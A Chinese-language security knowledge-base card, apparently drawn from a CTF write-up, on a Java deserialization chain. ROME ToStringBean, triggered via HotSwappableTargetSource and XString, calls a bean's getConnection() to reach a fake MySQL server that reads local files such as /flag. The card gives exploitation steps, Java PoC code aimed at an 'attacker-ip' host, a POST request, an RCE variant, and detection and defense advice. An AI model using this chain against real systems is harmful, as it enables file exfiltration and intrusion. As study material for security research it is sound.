---
id: web-java-deser-rome-tostringbean-getconnection-jdbc-attack
title: ROME ToStringBean 任意 getter 桥接业务 getConnection：HotSwappableTargetSource+XString 触发后连伪 MySQL 读本地文件（TemplatesImpl 黑名单绕过）
type: scenario
domain: web
path: web/java/deserialization
technique: rome-tostringbean-getconnection-jdbc-file-read
aliases:
- ToStringBean 调任意 getter 到 getConnection
- HotSwappableTargetSource XString ToStringBean JDBC
- 黑名单封 TemplatesImpl 后的替代 sink
- 反序列化触发 JDBC 连接
- Database#getConnection 链
- rome 任意 getter JDBC attack
tags:
- java
- deserialization
- gadget
- rome
- spring-aop
- hotswappabletargetsource
- xstring
- tostringbean
- jdbc
- mysql
- local-infile
- file-read
- blacklist-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V797
  verified_at: '2026-11-15T03:12:03+08:00'
  notes: 已对照原文 content.md 与全部 11 图核对：01 依赖 rome 1.7.0/mysql-connector-java 8.0.12、03 IndexController readUTF(axb)+readInt(2022)+readObject、04 七类黑名单（BadAttributeValueExpException/ObjectBean/EqualsBean/TemplatesImpl/Runtime/SignedObject/RowSetImpl）、05 Database implements Serializable 且 getConnection 拼接 jdbc:database://host:5432/axb?user=username&password+password、06 过滤器仅拦显式 autoDeserialize=true/allowLoadLocalInfile=true、08 XString.equals 调 obj2.toString()、10/11 反序列化触发成功并读回 /flag。HSTS.hashCode 固定类哈希、先 HSTS(ToStringBean) 后 HSTS(XString) 的 putVal 触发顺序、ToStringBean 任意 getter 桥、PoC 前缀与前缀协议均与原文一致；本地用 javap 核对 rome 1.7.0 可序列化实例 toString 与 2.1.0 仅静态 toString 非 Serializable，支撑 ROME<1.12.0 版本边界。未验证点：PoC 未本机复跑；黑名单/过滤器为题目代码，非通用组件漏洞；无 CVE，affected_versions 原文未给受影响区间（1.7.0 仅为题目环境），故未设置。
---

## 一句话结论

当原生反序列化黑名单封掉了 TemplatesImpl、ObjectBean、EqualsBean、BadAttributeValueExpException、SignedObject、JdbcRowSetImpl、Runtime 等常见链，但漏掉 ROME 的 `ToStringBean` 与 Spring 的 `HotSwappableTargetSource`/JDK 的 `XString` 时，可用「两个 HotSwappableTargetSource 作 HashMap key → putVal 桶内比较 → HSTS.equals → XString.equals → ToStringBean.toString」触发 ToStringBean 对被包裹对象反射调用所有 getter；把 getter sink 从 TemplatesImpl 换成业务层可序列化 bean 的 `getConnection()`（内部用可控字段拼 JDBC URL 并 `DriverManager.getConnection`），即可在反序列化时连向攻击者伪 MySQL 服务端，用 LOCAL INFILE 读回目标本地文件。

## 原理

- **触发段**：`HotSwappableTargetSource.hashCode()` 返回固定类哈希，两个实例天然同桶；`HashMap.readObject → putVal` 比较第二个 key 时调用 `HotSwappableTargetSource.equals`，其实现把比较转发给两个 target。先放 `HSTS(ToStringBean)`、后放 `HSTS(XString)`，第二次 putVal 调用的是后放 key 的 equals，即 `XString.equals(ToStringBean)`；`XString.equals` 走 `str().equals(obj2.toString())`，调用 `ToStringBean.toString()`。顺序反了链就断。
- **ToStringBean 是任意 getter 桥**：`toString()` 用 `BeanIntrospector.getPropertyDescriptors(_beanClass)` 取属性描述符，对 `_obj` 逐个 `Method.invoke`。把 `_beanClass` 设为业务 bean 的 Class、`_obj` 设为填好字段的实例，就会调用它的全部无参 getter——包括 `getConnection()`。
- **sink 为什么有效**：业务代码里「获取数据库连接」的 getter 通常把内部 `database`/`host`/`username`/`password` 字段拼成 JDBC URL 后 `DriverManager.getConnection(url)`；这些字段是普通 Java 字段，可在序列化前任意设置，于是反序列化触发 getter 时连接目标由攻击者决定。
- **为什么能读文件**：MySQL 协议中 `LOAD DATA LOCAL INFILE` 的方向是「客户端读本地文件上传给服务端」。伪 MySQL 服务端完成握手后主动发 0xFB 文件请求包（或按约定用户名前缀选择要读的路径），客户端驱动读取应用主机文件并回传。
- **黑名单绕过点**：该链不需要 TemplatesImpl/JdbcRowSetImpl/SignedObject 等被 ban 的类，只需要 ToStringBean（ROME < 1.12.0 才可作 gadget）、HotSwappableTargetSource（spring-aop）与 XString（JDK 自带）。只按「常见 gadget 类名」做黑名单时，这类「库组件 + 业务 getter」组合不会被覆盖。

## 触发条件

- 目标是 Java 原生反序列化入口（ObjectInputStream），且 `resolveClass` 黑名单未包含 `com.rometools.rome.feed.impl.ToStringBean`、`org.springframework.aop.target.HotSwappableTargetSource`、`com.sun.org.apache.xpath.internal.objects.XString`。
- classpath 同时存在 rome（原文 1.7.0）与 spring-aop；ROME 1.12.0 起 `ToStringBean.toString` 改为静态方法，此链失效。
- 业务代码存在可序列化的 bean，其某个无参 getter 会用可控字段建立 JDBC 连接（`getConnection` 一类）。
- 目标可出网连到攻击者伪 MySQL 服务端；驱动版本允许 LOCAL INFILE（旧版默认开启，新版需额外参数）。

## 利用步骤

1. 构造业务 bean：设置 `database=mysql`、`host=攻击者IP`、`username` 为伪服务端约定的文件名前缀（如 `fileread_/flag`）并可顺带注入 `&maxAllowedPacket=655360`、`password` 任意。
2. `new ToStringBean(BizBean.class, bean)` 作为第一个 HSTS 的 target；`new XString("xxx")` 作为第二个 HSTS 的 target。
3. 用反射构造 `HashMap`：`size=2`，table 手工放两个 `HashMap$Node`，键分别为两个 HSTS（先 ToStringBean 后 XString），避免本地 `put` 提前触发链。
4. 按入口协议补前缀（示例入口先 `readUTF`/`readInt` 校验，再 `readObject`），`ObjectOutputStream` 依次 `writeUTF("axb")`、`writeInt(2022)`、`writeObject(map)`，Base64 后发送。
5. 启动伪 MySQL 服务端（如 MySQL_Fake_Server），在日志中确认收到 `Start Reading File:<path>` 与文件内容。

## PoC

```java
Database db = new Database();
db.setDatabase("mysql");
db.setHost("attacker-ip");
db.setUsername("fileread_/flag&maxAllowedPacket=655360");
db.setPassword("root");

ToStringBean tsb = new ToStringBean(Database.class, db);
HotSwappableTargetSource v1 = new HotSwappableTargetSource(tsb);
HotSwappableTargetSource v2 = new HotSwappableTargetSource(new XString("xxx"));

HashMap<Object,Object> map = new HashMap<>();
setFieldValue(map, "size", 2);
Object[] table = (Object[]) Array.newInstance(Class.forName("java.util.HashMap$Node"), 2);
table[0] = newNode(0, v1, v1, null);   // 先放 ToStringBean 包装器
table[1] = newNode(0, v2, v2, null);   // 后放 XString 包装器
setFieldValue(map, "table", table);

ByteArrayOutputStream bos = new ByteArrayOutputStream();
ObjectOutputStream oos = new ObjectOutputStream(bos);
oos.writeUTF("axb"); oos.writeInt(2022); oos.writeObject(map);   // 前缀按入口要求
```

```http
POST /read HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

data=<Base64 序列化数据>
```

伪 MySQL 服务端日志回显 `Start Reading File:/flag` 及文件内容。

## 变体与关联

- 若 TemplatesImpl 未被封：同一触发段直接把 target 换成 `new ToStringBean(Templates.class, templatesImpl)` 即 RCE。
- 任意 getter 触发面还可换 Vaadin `NestedMethodProperty`（见关联卡），sink 同样是业务 `getConnection`。
- JDBC 侧过滤器只拦显式 `allowLoadLocalInfile=true` 时，可配合省略参数依赖旧驱动默认值 + username 参数注入，见 [[web-java-component-jdbc-mysql-default-local-infile-filter-bypass]]。
- 关联：[[web-java-deser-rome-spring-hotswappable-xstring-tostringbean-templatesimpl]]（同触发段、TemplatesImpl sink）、[[web-java-deser-special-component-tostring-bridge-sink-compatibility]]（ToStringBean 作桥的 sink 兼容性）、[[web-java-deser-vaadin-nestedmethodproperty-getconnection-fake-mysql-file-read]]（不同触发、同 getConnection sink）。

## 检测与防御

- 黑名单不要只枚举常见 gadget 类名：同时封 ROME 全系（或升级 ROME ≥ 1.12.0）、`HotSwappableTargetSource`、`XString` 等触发组件；更稳妥的是白名单反序列化。
- 审计业务 bean：凡是 `Serializable` 且有无参 getter 会发起网络/数据库连接、文件操作的类，都可能被 toString 桥当成 sink。
- 检测：序列化流中出现 `com.rometools.rome.feed.impl.ToStringBean`、`org.springframework.aop.target.HotSwappableTargetSource`、`com.sun.org.apache.xpath.internal.objects.XString`；应用主机向非配置内网/公网地址发起 MySQL 握手。
- 防御：数据库驱动关闭 LOCAL INFILE（新版默认关闭）、限制出网、最小权限运行。
